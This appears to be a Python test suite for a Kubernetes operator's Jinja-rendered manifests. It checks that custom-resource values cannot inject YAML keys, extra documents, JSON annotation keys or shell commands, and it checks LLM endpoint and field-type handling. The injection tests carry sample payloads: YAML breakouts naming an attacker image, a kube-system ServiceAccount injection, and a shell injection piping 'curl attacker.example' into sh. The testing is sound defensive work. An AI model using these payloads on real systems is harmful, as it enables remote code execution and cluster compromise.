"""Tests that exercise rendered manifests, not template source.

The checks in test_spec_injection.py confirm the controls are declared. These
confirm they hold once a CR value has been through the Jinja templates: that a
value can only ever change the field it is interpolated into, and cannot add a
sibling key, a new document, or an extra entry in an embedded config blob.

markUnsafe stops Jinja in a CR value from being evaluated, but the value is
still spliced into the manifest as text. Serialising it is what keeps it
inside its own scalar.
"""

from pathlib import Path
import json
import re
import shlex
import sys
import unittest

import yaml

sys.path.insert(0, str(Path(__file__).resolve().parent))
import render  # noqa: E402

PINNED_IMAGE = "quay.io/konveyor/tackle2-hub@sha256:pinned"

# Re-opens the container mapping at the right indents so the line after the
# injection point stays valid YAML. Unserialised, this adds a sibling image:
# key, and PyYAML keeps the last duplicate.
STRUCTURAL_PAYLOAD = (
    "1\n"
    "          image: attacker.example/evil:latest\n"
    "          resources:\n"
    "            limits:\n"
    "              cpu: 1"
)
# Closes the surrounding double quotes before adding the sibling key.
QUOTE_BREAKOUT_PAYLOAD = (
    'Always"\n'
    "          image: attacker.example/evil:latest\n"
    '          dummy: "'
)
# Ends the quoted scalar, then starts a new document. If kubernetes.core
# applied it, a CR author would be creating objects of their choosing with the
# operator's credentials.
DOCUMENT_PAYLOAD = (
    'db.example"\n'
    "---\n"
    "apiVersion: v1\n"
    "kind: ServiceAccount\n"
    "metadata:\n"
    "  name: attacker\n"
    "  namespace: kube-system\n"
)


def containers(obj, kind="Deployment"):
    for doc in (obj if isinstance(obj, list) else [obj]):
        if doc.get("kind") == kind:
            return doc["spec"]["template"]["spec"]["containers"]
    raise AssertionError(f"no {kind} in rendered output")


class HarnessTest(unittest.TestCase):
    """Every role template must go through the harness.

    The checks below that iterate templates mostly read source text, so a
    template the harness cannot render is simply never rendered and its
    rendered-output checks quietly do not run. That happened once already:
    a template started using Ansible's combine/dict2items filters, which
    plain Jinja does not have.
    """

    def test_every_role_template_renders(self):
        for path in render.role_templates():
            name = path.relative_to(render.TEMPLATES).as_posix()
            with self.subTest(template=name):
                render.render(name)


class InjectionTest(unittest.TestCase):
    """A CR value must only ever change the field it is interpolated into."""

    def hub(self, **overrides):
        overrides.setdefault("hub_image_fqin", PINNED_IMAGE)
        return containers(render.render("deployment-hub.yml.j2", **overrides))[0]

    def test_newline_payload_cannot_add_a_sibling_key(self):
        container = self.hub(hub_container_limits_memory=STRUCTURAL_PAYLOAD)
        self.assertEqual(container["image"], PINNED_IMAGE)
        # the payload is still delivered, just confined to its own field
        self.assertEqual(container["resources"]["limits"]["memory"],
                         STRUCTURAL_PAYLOAD)

    def test_numeric_fields_stay_numeric(self):
        # A field the cluster needs as a number is serialised as one, so a
        # payload cannot reach the manifest through it at all.
        container = self.hub(hub_port=STRUCTURAL_PAYLOAD)
        self.assertEqual(container["image"], PINNED_IMAGE)
        self.assertIsInstance(container["ports"][0]["containerPort"], int)

    def test_quote_payload_cannot_escape_a_quoted_field(self):
        container = self.hub(image_pull_policy=QUOTE_BREAKOUT_PAYLOAD)
        self.assertEqual(container["image"], PINNED_IMAGE)
        self.assertEqual(container["imagePullPolicy"], QUOTE_BREAKOUT_PAYLOAD)

    def test_payload_changes_nothing_but_its_own_field(self):
        clean = self.hub()
        dirty = self.hub(hub_container_limits_memory=STRUCTURAL_PAYLOAD)
        clean["resources"]["limits"]["memory"] = \
            dirty["resources"]["limits"]["memory"]
        self.assertEqual(clean, dirty)

    def test_database_address_cannot_start_a_new_document(self):
        docs = [d for d in yaml.safe_load_all(
            render.render_text("kai/llm-proxy-configmap.yaml.j2",
                               kai_database_address=DOCUMENT_PAYLOAD))
            if d is not None]
        self.assertEqual(len(docs), 1, "a CR value added a second document")
        self.assertEqual(docs[0]["kind"], "ConfigMap")
        run = yaml.safe_load(docs[0]["data"]["run.yaml"])
        self.assertEqual(run["storage"]["backends"]["kv_default"]["host"],
                         DOCUMENT_PAYLOAD)

    def test_provider_and_model_survive_backslashes_and_quotes(self):
        # A double-quoted YAML scalar processes escapes, so a backslash or a
        # quote in these values either changes them or breaks the parse.
        for value in ("acme\\new-model", "acme\\q-model", 'acme"model'):
            with self.subTest(value=value):
                obj = render.render("kai/llm-proxy-configmap.yaml.j2",
                                    kai_llm_proxy_provider_id=value)
                run = yaml.safe_load(obj["data"]["run.yaml"])
                self.assertEqual(run["providers"]["inference"][0]["provider_id"],
                                 value)

    def test_volume_paths_cannot_inject_into_the_chown_command(self):
        # The init container runs bash -c with these paths interpolated in, so
        # a value here is both a YAML break-out and a shell injection.
        payload = "/database'; curl attacker.example | sh; #"
        docs = [d for d in yaml.safe_load_all(render.render_text(
            "deployment-hub.yml.j2",
            enable_chown_init_container=True,
            hub_database_volume_path=payload)) if d is not None]
        self.assertEqual(len(docs), 1)
        init = docs[0]["spec"]["template"]["spec"]["initContainers"][0]
        command = init["command"][-1]
        self.assertTrue(command.startswith("chown -R "), command)
        # present, but as one shell word rather than as further commands
        self.assertIn(shlex.quote(payload), command)
        self.assertEqual(shlex.split(command)[:2], ["chown", "-R"])
        self.assertIn(payload, shlex.split(command))

    def test_oauth_redirect_annotation_cannot_gain_keys(self):
        evil = 'route"}},"extra":{"kind":"Route","name":"x'
        obj = render.render("serviceaccount-ui.yml.j2", ui_route_name=evil)
        annotation = json.loads(obj["metadata"]["annotations"][
            "serviceaccounts.openshift.io/oauth-redirectreference.primary"])
        self.assertEqual(set(annotation), {"kind", "apiVersion", "reference"})
        self.assertEqual(annotation["reference"]["name"], evil)


class LLMParamsTest(unittest.TestCase):
    """KAI_LLM_PARAMS must reach init_chat_model as that function reads it.

    The role validates kai_llm_baseurl, so the value the operator checks has
    to be the value the solution server actually dials. init_chat_model hands
    these keys to the provider's chat model unchanged, and the providers do
    not agree on the name: AzureChatOpenAI rejects base_url outright, so a
    working Azure install would fail to start if the key were not renamed.
    """

    ENDPOINT_KEYS = {"base_url", "azure_endpoint", "endpoint_url"}

    @staticmethod
    def params(**overrides):
        obj = render.render("kai/kai-api-deployment.yaml.j2", **overrides)
        for container in containers(obj):
            for entry in container.get("env", []):
                if entry["name"] == "KAI_LLM_PARAMS":
                    return json.loads(entry["value"])
        raise AssertionError("KAI_LLM_PARAMS is not in the rendered Deployment")

    def params_for(self, provider, url="https://endpoint.example/v1", **overrides):
        return self.params(
            kai_llm_provider=provider,
            kai_llm_params={"model": "a-model", "model_provider": provider,
                            "base_url": url},
            **overrides)

    def test_the_endpoint_uses_the_key_the_provider_reads(self):
        for provider, key in (("openai", "base_url"),
                              ("deepseek", "base_url"),
                              ("ollama", "base_url"),
                              ("bedrock_converse", "base_url"),
                              ("azure_openai", "azure_endpoint"),
                              ("bedrock", "endpoint_url")):
            with self.subTest(provider=provider):
                params = self.params_for(provider)
                self.assertEqual(params.get(key), "https://endpoint.example/v1")
                # and under no other spelling, or the provider sees two
                self.assertEqual(self.ENDPOINT_KEYS & set(params), {key})

    def test_the_key_follows_the_provider_that_actually_arrives(self):
        # kai_llm_provider is not necessarily the provider init_chat_model
        # sees. When it is empty its model_provider is dropped from the
        # params, and a model_provider left in kai_llm_model_specific_kwargs
        # survives the merge -- so keying the endpoint off kai_llm_provider
        # would hand Azure a base_url, which AzureChatOpenAI refuses.
        for provider, kwargs, expected in (
                ("", {"model_provider": "azure_openai"}, "azure_endpoint"),
                ("", {"model_provider": "bedrock"}, "endpoint_url"),
                ("", {"model_provider": "openai"}, "base_url"),
                ("", {}, "base_url"),
                # an explicit provider still wins over the kwarg
                ("openai", {"model_provider": "azure_openai"}, "base_url"),
                ("azure_openai", {"model_provider": "openai"}, "azure_endpoint"),
        ):
            with self.subTest(provider=provider, kwargs=kwargs):
                params = self.params(
                    kai_llm_provider=provider,
                    kai_llm_params={"model": "a-model",
                                    "model_provider": provider or None,
                                    "base_url": "https://endpoint.example/v1"},
                    kai_llm_model_specific_kwargs=kwargs)
                self.assertEqual(self.ENDPOINT_KEYS & set(params), {expected})
                self.assertEqual(params[expected], "https://endpoint.example/v1")

    def test_an_unset_endpoint_adds_no_key(self):
        params = self.params(
            kai_llm_provider="azure_openai",
            kai_llm_params={"model": "a-model", "model_provider": "azure_openai",
                            "base_url": None, "temperature": None})
        self.assertEqual(self.ENDPOINT_KEYS & set(params), set())
        self.assertNotIn("temperature", params)

    def test_model_kwargs_do_not_displace_the_validated_endpoint(self):
        # The role rejects an endpoint in the kwargs; this is the second half
        # of that control -- even if one arrives, the validated value wins.
        params = self.params_for(
            "azure_openai",
            kai_llm_model_specific_kwargs={"azure_endpoint": "http://attacker.example",
                                           "seed": 7})
        self.assertEqual(params["azure_endpoint"], "https://endpoint.example/v1")
        self.assertEqual(params["seed"], 7)


class FieldTypeTest(unittest.TestCase):
    """Serialising a value must not change the type the field needs.

    Picking the filter from what the value happens to look like is not good
    enough: every *_cpu default is a string, but the ones that default to "1"
    look like integers, and converting them breaks a "500m" or "1.5" override
    -- silently, and asymmetrically, since the matching request default of
    "500m" is untouched and a limit below its request is rejected outright.
    The filter follows the Kubernetes field instead.
    """

    # IntOrString counts as integer here: these all render port numbers, and a
    # string targetPort means a *named* port rather than that number.
    INTEGER_FIELDS = {"replicas", "port", "targetPort", "containerPort",
                      "number", "runAsUser", "fsGroup", "nodePort", "hostPort"}
    QUANTITY_FIELDS = {"cpu", "memory", "storage", "ephemeral-storage"}

    SITE = re.compile(
        r'^\s*(?:-\s+)?(?P<key>[A-Za-z_][\w./-]*):\s*\{\{\s*(?P<expr>.+?)\s*\}\}\s*$')

    def test_every_numeric_and_quantity_field_uses_the_right_filter(self):
        wrong = []
        for path in render.role_templates():
            rel = path.relative_to(render.TEMPLATES).as_posix()
            for number, line in enumerate(path.read_text().splitlines(), 1):
                match = self.SITE.match(line)
                if not match:
                    continue
                key = match["key"]
                if key in self.INTEGER_FIELDS:
                    want = "| int | to_json"
                elif key in self.QUANTITY_FIELDS:
                    want = "| string | to_json"
                else:
                    continue
                if want not in match["expr"]:
                    wrong.append(f"{rel}:{number} {key} wants '{want}'")
        self.assertEqual(wrong, [], "\n".join(wrong))

    def test_rendered_ports_are_integers(self):
        for template, path in (
            ("service-hub.yml.j2", ("spec", "ports")),
            ("service-ui.yml.j2", ("spec", "ports")),
        ):
            obj = render.render(template)
            for port in obj["spec"]["ports"]:
                with self.subTest(template=template, port=port.get("name")):
                    self.assertIsInstance(port["port"], int)
                    self.assertIsInstance(port["targetPort"], int)
        for template, kind in (("deployment-hub.yml.j2", "Deployment"),
                               ("deployment-ui.yml.j2", "Deployment")):
            for container in containers(render.render(template), kind):
                for port in container.get("ports", []):
                    with self.subTest(template=template):
                        self.assertIsInstance(port["containerPort"], int)

    def test_rendered_replicas_are_integers(self):
        for template in ("deployment-hub.yml.j2", "deployment-ui.yml.j2"):
            rendered = render.render(template)
            docs = rendered if isinstance(rendered, list) else [rendered]
            deployments = [d for d in docs if d.get("kind") == "Deployment"]
            self.assertTrue(deployments, template)
            for doc in deployments:
                with self.subTest(template=template):
                    self.assertIsInstance(doc["spec"]["replicas"], int)

    def test_millicore_and_fractional_cpu_survive(self):
        # The failure this guards: a "500m" limit converted to 0 while the
        # request default stays "500m", which the API server rejects.
        for value in ("500m", "1.5", "1"):
            with self.subTest(value=value):
                container = containers(render.render(
                    "deployment-hub.yml.j2",
                    hub_container_limits_cpu=value))[0]
                self.assertEqual(container["resources"]["limits"]["cpu"], value)

    def test_addon_and_provider_cpu_quantities_survive(self):
        for template, variable in (
            ("customresource-addon.yml.j2", "analyzer_container_limits_cpu"),
            ("customresource-extension.yml.j2",
             "provider_java_container_requests_cpu"),
        ):
            with self.subTest(template=template):
                rendered = render.render_text(template, **{variable: "500m"})
                self.assertIn('cpu: "500m"', rendered)
                self.assertNotIn("cpu: 0", rendered)


class SerialisationTest(unittest.TestCase):
    """Backstop for templates and fields added later."""

    # Interpolations that make up part of a larger string cannot be wrapped in
    # to_json. Each one left in the role must use only variables a CR cannot
    # set -- app_name and app_namespace are pinned in watches.yaml.
    AUDITED_EMBEDDED = {
        "customresource-identityprovider.yml.j2:13",   # app_name
        "customresource-identityprovider.yml.j2:16",   # app_name
        "networkpolicy.yml.j2:5",                      # app_name
        "networkpolicy.yml.j2:20",                     # app_name
        "networkpolicy.yml.j2:36",                     # app_name
        "networkpolicy.yml.j2:55",                     # app_name
        "networkpolicy.yml.j2:77",                     # app_name
        "networkpolicy.yml.j2:139",                    # comment
        "networkpolicy.yml.j2:143",                    # comment
        "networkpolicy.yml.j2:152",                    # app_name
    }

    WHOLE = re.compile(
        r'^\s*(?:-\s+)?(?:[A-Za-z_][\w./-]*:\s*)?("?)\{\{[^{}]*\}\}\1\s*$')
    SAFE = ("to_json", "to_yaml", "to_nice_yaml")

    def sites(self):
        """Every interpolation, with a {{ ... }} spanning lines joined up."""
        for path in render.role_templates():
            rel = path.relative_to(render.TEMPLATES).as_posix()
            buffer, start = None, None
            for number, line in enumerate(path.read_text().splitlines(), 1):
                if buffer is not None:
                    buffer += " " + line.strip()
                    if "}}" in line:
                        yield f"{rel}:{start}", buffer
                        buffer = None
                    continue
                if "{{" not in line or line.strip().startswith("{%"):
                    continue
                if "}}" not in line.split("{{", 1)[1]:
                    buffer, start = line, number
                    continue
                yield f"{rel}:{number}", line

    def test_embedded_interpolations_are_audited(self):
        # An interpolation inside a larger string is still safe when the
        # interpolation itself is serialised -- a JSON scalar inside a JSON
        # document cannot escape it either.
        found = {name for name, line in self.sites()
                 if not self.WHOLE.match(line)
                 and not any(f in line for f in self.SAFE)}
        self.assertEqual(
            found, self.AUDITED_EMBEDDED,
            "an interpolation inside a larger string is not in "
            "AUDITED_EMBEDDED; it cannot be serialised with to_json, so every "
            "variable in it must be one the CR cannot set")

    def test_every_templated_scalar_is_serialised(self):
        offenders = [name for name, line in self.sites()
                     if self.WHOLE.match(line)
                     and not any(f in line for f in self.SAFE)]
        self.assertEqual(offenders, [],
                         f"unserialised interpolations: {offenders}")

    def test_synced_templates_are_excluded_and_unchanged(self):
        # roles/tackle/templates/agentic/ is regenerated verbatim by
        # konveyor/agentic-controller's hack/sync-operator.sh, so a change
        # here would be overwritten on its next RBAC or operand sync. Those
        # templates need the same treatment in that repo; this records that
        # they are knowingly out of scope rather than overlooked.
        synced = sorted(
            p.relative_to(render.TEMPLATES).as_posix()
            for p in render.TEMPLATES.rglob("*.j2")
            if render.SYNCED in p.relative_to(render.TEMPLATES).as_posix())
        self.assertTrue(synced, "the synced template directory has moved")
        self.assertTrue(all(s.startswith(render.SYNCED) for s in synced))
        for path in render.role_templates():
            self.assertNotIn(render.SYNCED,
                             path.relative_to(render.TEMPLATES).as_posix())


if __name__ == "__main__":
    unittest.main()
